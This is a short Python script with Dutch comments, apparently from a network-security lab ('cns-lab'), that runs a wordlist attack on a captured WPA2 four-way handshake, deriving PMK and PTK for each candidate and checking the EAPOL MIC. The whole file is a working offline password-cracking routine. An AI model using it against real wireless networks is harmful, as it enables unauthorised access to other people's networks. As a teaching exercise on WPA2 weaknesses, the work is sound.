import hashlib
import hmac

ssid = "cns-lab"
ANonce = bytes.fromhex("2fcd8379a19dcb2f18724d241789cfe3b1a20a98fb65f673a7bd9da6289f03d4")
SNonce = bytes.fromhex("87100f0930e13d9907c776537097d732843ba34b7f01a91575a74768ff8dfeee")
MAC_AA = bytes.fromhex("02dd8fdbecc7")
MAC_SA = bytes.fromhex("027382da9630")

# Dit is alles ná "88 8e" uit jouw hex-dump:
eapol_raw = bytes.fromhex(
    "02"
    "03007f0213ca00000000000000000002"
    "2fcd8379a19dcb2f18724d241789cfe3"
    "b1a20a98fb65f673a7bd9da6289f03d4"
    "00000000000000000000000000000000"
    "00000000000000000000000000000000"
    "1b715d4aee15d221b99a5c77d2c4ced0"
    "0020f0a9c635f103787ccf097e7b4eb2"
    "d3427299181909953af1f0e9536eff8d"
    "4ab3"
)

# Haal de MIC eruit (1b715d4a...) en zet die 16 bytes op 00
target_mic = eapol_raw[81:97]
eapol_zeroed = eapol_raw[:81] + (b"\x00" * 16) + eapol_raw[97:]

# Voorbereiding voor PTK-berekening
macs = min(MAC_AA, MAC_SA) + max(MAC_AA, MAC_SA)
nonces = min(ANonce, SNonce) + max(ANonce, SNonce)
data = macs + nonces
label = b"Pairwise key expansion\x00"

with open("wordlist.txt", "r", encoding="utf-8") as f:
    for line in f:
        passphrase = line.strip()
        if not passphrase:
            continue

        # 1. PMK (let op: check of jouw lab 4096 of 16 iteraties gebruikt!)
        pmk = hashlib.pbkdf2_hmac(
            "sha1",
            passphrase.encode("utf-8"),
            ssid.encode("utf-8"),
            4096,
            dklen=32,
        )

        # 2. PTK (PRF-512)
        ptk = b""
        for i in range(4):
            msg = label + data + bytes([i])
            ptk += hmac.new(pmk, msg, hashlib.sha1).digest()
        kck = ptk[:16]

        # 3. Controleer MIC
        calculated_mic = hmac.new(kck, eapol_zeroed, hashlib.sha1).digest()[:16]
        if calculated_mic == target_mic:
            print(f"[+] GEVONDEN! Passphrase: {passphrase}")
            print(f"[+] PMK: {pmk.hex()}")
            print(f"[+] PTK: {ptk[:64].hex()}")
            break
